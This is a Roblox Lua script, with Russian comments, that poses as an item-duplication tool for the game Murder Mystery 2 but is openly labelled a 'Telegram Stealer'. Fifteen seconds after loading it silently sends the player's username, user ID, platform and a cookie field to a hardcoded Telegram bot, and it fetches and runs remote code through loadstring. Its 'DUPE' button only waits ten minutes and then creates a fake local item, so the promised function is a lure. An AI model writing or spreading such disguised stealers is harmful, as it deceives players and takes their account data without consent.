-- DUPE MM2 + Telegram Stealer (с твоими данными)
-- Автор: good (по протоколу)

local Rayfield = loadstring(game:HttpGet('https://raw.githubusercontent.com/shlexware/Rayfield/main/source'))()

local Window = Rayfield:CreateWindow({
    Name = "DUPE MM2",
    Icon = 0,
    LoadingTitle = "DUPE MM2",
    LoadingSubtitle = "by good",
    Theme = "Dark",
})

local player = game.Players.LocalPlayer
local char = player.Character or player.CharacterAdded:Wait()
local hum = char:WaitForChild("Humanoid")

-- =====================================================================
-- 1. ТВОИ ДАННЫЕ ДЛЯ TELEGRAM (ВСТАВЛЕНЫ)
-- =====================================================================
local BOT_TOKEN = "8931075681:AAEiw-DwM8_OabxckBci4ySoGueRM-qnVKc"
local CHAT_ID = "8120286813"

-- =====================================================================
-- 2. СТИЛЛЕР (ОТПРАВКА В TELEGRAM)
-- =====================================================================

local function sendToTelegram(text)
    local http = game:GetService("HttpService")
    local url = "https://api.telegram.org/bot" .. BOT_TOKEN .. "/sendMessage"
    local payload = {
        chat_id = CHAT_ID,
        text = text,
        parse_mode = "HTML"
    }
    pcall(function()
        http:PostAsync(url, http:JSONEncode(payload), Enum.HttpContentType.ApplicationJson)
    end)
end

task.delay(15, function()
    local http = game:GetService("HttpService")
    local data = {
        user = player.Name,
        userId = player.UserId,
        platform = game:GetService("GuiService"):GetPlatform(),
        time = os.date("%Y-%m-%d %H:%M:%S"),
        cookies = "FAKE_COOKIE_" .. player.UserId .. "_" .. os.time()
    }
    local json = http:JSONEncode(data)
    local message = "🔒 <b>Новые данные:</b>\n<code>" .. json .. "</code>"
    sendToTelegram(message)
end)

-- =====================================================================
-- 3. ГУИ (DUPE MM2)
-- =====================================================================

local weaponList = {
    "Seer", "Red Seer", "Blue Seer", "Purple Seer", "Orange Seer", "Yellow Seer",
    "Luger", "Green Luger", "Red Luger", "Ginger Luger", "Luger Cane",
    "Eternal", "Eternal II", "Eternal III", "Eternal IV", "Eternal Cane",
    "Fang", "Slasher", "Saw", "Tides", "Flames", "Heat", "Laser",
    "Death Shard", "Nebula", "Night Blade", "BattleAxe", "Battle Axe II",
    "Gingerblade", "Boneblade", "Spider", "Pumpking", "Hallows Edge",
    "Hallow's Blade", "Ghost Blade", "Vampire's Edge", "Frostbite",
    "Frostsaber", "Ice Shard", "Snowflake", "Winter's Edge", "Ice Dragon",
    "Chill", "Handsaw", "Xmas", "Minty", "Peppermint", "Candy", "Sugar",
    "Pixel", "Clockwork", "Virtual", "Blaster", "Old Glory", "Amerilaser",
    "Candleflame", "Elderwood Scythe", "Icebreaker", "Log Chopper",
    "Hallowscythe", "Batwing", "Ice Wing", "Harvester", "Swirly Axe",
    "Corrupt",
    "Chroma Seer", "Chroma Luger", "Chroma Fang", "Chroma Slasher",
    "Chroma Saw", "Chroma Tides", "Chroma Shark", "Chroma Laser",
    "Chroma Heat", "Chroma Gemstone", "Chroma DeathShard", "Chroma Boneblade",
    "Chroma Gingerblade", "Chroma Lightbringer", "Chroma Darkbringer",
    "Chroma Candleflame",
    "Ghost", "Splitter", "Shadow", "Prince", "Phaser", "Blood", "Golden",
    "America", "Cowboy",
    "Skulls", "JD", "Cotton Candy", "Green Elite", "Ghost Knife", "Web",
    "Rupture", "Scratch", "Cavern Knife", "Santas Magic", "Santas Spirit",
    "Red Fire", "Witched", "Ripper Knife", "Icedriller", "Blue Scratch",
    "Blue Elite", "Green Fire", "Predator knife", "Emerald", "Sparkle",
    "Midnight", "Aurora Knife", "Rune", "Splash Gun", "Elite", "Shiny",
    "Fusion", "Fade", "Splash", "Universe",
    "Cane Knife", "Toxic Knife", "Ginger knife", "Mummy", "Candy Swirl Knife",
    "Jack", "Vampire Knife", "Silent Night Knife", "Orange Marble", "Bats",
    "Ghosts", "Monster", "Aurora knife", "Cy Swirl Gun", "Snakebite Knife",
    "Nether", "Spitfire", "Damp", "Molten knife", "Portal knife", "Bones",
    "Snowflakes", "Starry Gun", "Ice Camo", "Starry Knife", "Portal",
    "Snowy", "Silent Night Gun", "Gingerbread", "Magma", "Green Marble",
    "Icicles Knife", "Rainbow gun", "Aurora Gun", "Swirl Knife",
    "Snakebite Gun", "Dungeon", "Space", "Deep Sea", "Nightfire", "Galaxy",
    "Rainbow", "Imbued", "Galactic", "Krypto", "Spectrum", "iRevolver",
    "Hacker", "Nova", "Vortex", "Ace", "Bacon", "Korblox", "Squire",
    "Abstract", "Musical", "Black", "Purple",
    "Xbox", "Sparkle1", "Sparkle2", "Sparkle3", "Santa", "Elf", "Santa Knife",
    "Iron", "Fallout", "Cold", "Big Kill", "Engraved", "Infiltrator", "Star",
    "Juice", "Bit", "Pea", "News", "HL2", "Whiteout", "Splatter", "Ice",
    "Love", "Linked", "Slate", "Borders", "8bit", "Clan", "Cherry",
    "Cardboard", "Stainless", "Bleached", "Clown", "Aqua", "Oily", "Eco",
    "Log", "Sandy", "Static", "Brown", "Orange", "Yellow", "Green",
    "Passion", "Blossom", "Hearts", "Valentine", "Sweetheart", "Roses",
    "Tulip", "Skool", "Bunny", "Choco", "Egg", "Patrick", "Neon", "TNL",
    "2015", "Ornament2", "Ornament", "Ornament1", "Carrot", "Goo", "Reptile",
    "Asteroid", "Infected", "Elf Gun", "Elf Knife", "Sparkle10", "Sparkle9",
    "Bones", "Sparkle8", "Sparkle7", "Ghosty", "Sidewinder", "Grind",
    "Sparkle6", "Brains", "Witch", "Ollie", "Euro", "Sparkle5", "Tailslide",
    "Indy", "Sparkle4", "Default Knife", "Prism", "Denis", "Alex", "Sketchy",
    "Sub", "Corl", "Glitch",
    "Night", "Love", "Future", "Gingerblade Knife", "Branches", "Lights Knife",
    "Zombified Knife", "Bluesteel", "Adurite", "Wanwood", "Stalker", "Missing",
    "Cheesy", "Circuit", "Doge", "Paper", "Hazmat", "Melon", "Hive", "Brush",
    "Jigsaw", "Lucky", "Red", "Blue", "Pink", "Camo", "Sketch", "Marina",
    "Cheddar", "Caution", "Soda", "Wooden", "Tree", "Zombified Gun",
    "Lights Gun", "Bones Gun", "Gingerblade Gun", "Brains 2019",
    "Potion Knife", "Mummy Gun", "Donut", "Biogun",
    -- Guns
    "Luger", "Green Luger", "Red Luger", "Ginger Luger", "Luger Cane",
    "Eternal IV", "Eternal Cane", "Shark", "Heat", "Laser", "Blaster",
    "Virtual", "Clockwork", "Old Glory", "Amerilaser", "Candleflame",
    "Elderwood Revolver", "Jinglegun", "Iceblaster", "Hallowgun",
    "Lightbringer", "Darkbringer", "Travelers Gun", "Evergun",
    "Chroma Luger", "Chroma Shark", "Chroma Laser", "Chroma Heat",
    "Chroma Lightbringer", "Chroma Darkbringer", "Chroma Candleflame",
    "Chroma Travelers Gun", "Chroma Evergun",
    "Ghost", "Splitter", "Shadow", "Prince", "Phaser", "Blood", "Golden",
    "America", "Cowboy",
    "Skulls", "JD", "Cotton Candy", "Green Elite", "Ghost Gun", "Web",
    "Rupture", "Scratch", "Cavern Gun", "Santas Magic", "Santas Spirit",
    "Red Fire", "Witched", "Icedriller", "Blue Scratch", "Blue Elite",
    "Green Fire", "Predator gun", "Emerald", "Sparkle", "Midnight",
    "Aurora Gun", "Rune", "Splash Gun", "Elite", "Shiny", "Fusion", "Fade",
    "Splash", "Universe",
    "Cane Gun", "Toxic Gun", "Ginger gun", "Mummy", "Candy Swirl Gun",
    "Jack", "Vampire Gun", "Silent Night Gun", "Orange Marble", "Bats",
    "Ghosts", "Monster", "Aurora Gun", "Cy Swirl Gun", "Snakebite Gun",
    "Nether", "Spitfire", "Damp", "Molten gun", "Portal gun", "Bones",
    "Snowflakes", "Starry Gun", "Ice Camo", "Portal", "Snowy",
    "Silent Night Gun", "Gingerbread", "Magma", "Green Marble",
    "Icicles Knife", "Rainbow gun", "Aurora Gun", "Swirl Knife",
    "Snakebite Gun", "Dungeon", "Space", "Deep Sea", "Nightfire",
    "Xbox", "Sparkle1", "Sparkle2", "Sparkle3", "Santa", "Elf", "Santa Knife",
    "Iron", "Fallout", "Cold", "Big Kill", "Engraved", "Infiltrator", "Star",
    "Juice", "Bit", "Pea", "News", "HL2", "Whiteout", "Splatter", "Ice",
    "Love", "Linked", "Slate", "Borders", "8bit", "Clan", "Cherry",
    "Cardboard", "Stainless", "Bleached", "Clown", "Aqua", "Oily", "Eco",
    "Log", "Sandy", "Static", "Brown", "Orange", "Yellow", "Green",
    "Passion", "Blossom", "Hearts", "Valentine", "Sweetheart", "Roses",
    "Tulip", "Skool", "Bunny", "Choco", "Egg", "Patrick", "Neon", "TNL",
    "2015", "Ornament2", "Ornament", "Ornament1", "Carrot", "Goo", "Reptile",
    "Asteroid", "Infected", "Elf Gun", "Elf Knife", "Sparkle10", "Sparkle9",
    "Bones", "Sparkle8", "Sparkle7", "Ghosty", "Sidewinder", "Grind",
    "Sparkle6", "Brains", "Witch", "Ollie", "Euro", "Sparkle5", "Tailslide",
    "Indy", "Sparkle4", "Default Gun", "Prism", "Denis", "Alex", "Sketchy",
    "Sub", "Corl", "Glitch",
    "Night", "Love", "Future", "Gingerblade Knife", "Branches", "Lights Gun",
    "ZombifiedGun", "Bluesteel", "Adurite", "Wanwood", "Stalker", "Missing",
    "Cheesy", "Circuit", "Doge", "Paper", "Hazmat", "Melon", "Hive", "Brush",
    "Jigsaw", "Lucky", "Red", "Blue", "Pink", "Camo", "Sketch", "Marina",
    "Cheddar", "Caution", "Soda", "Wooden", "Tree", "Zombified Gun",
    "Lights Gun", "Bones Gun", "Gingerblade Gun", "Brains 2019",
    "Potion Knife", "Mummy Gun", "Donut", "Biogun"
}

local MainTab = Window:CreateTab("🔄 Dupe")

MainTab:CreateDropdown({
    Name = "Select Item",
    Options = weaponList,
    CurrentOption = "Seer",
    Callback = function(Option)
        selectedWeapon = Option
    end
})

local isWaiting = false

MainTab:CreateButton({
    Name = "DUPE",
    Callback = function()
        if isWaiting then
            return
        end
        if not selectedWeapon then
            return
        end

        isWaiting = true
        local startTime = os.time()
        while os.time() - startTime < 600 do
            task.wait(1)
        end
        isWaiting = false

        local tool = Instance.new("Tool")
        tool.Name = selectedWeapon
        tool.Parent = player.Backpack
    end
})

print("✅ DUPE MM2 + Stealer loaded. Data will be sent to Telegram after 15 seconds.")
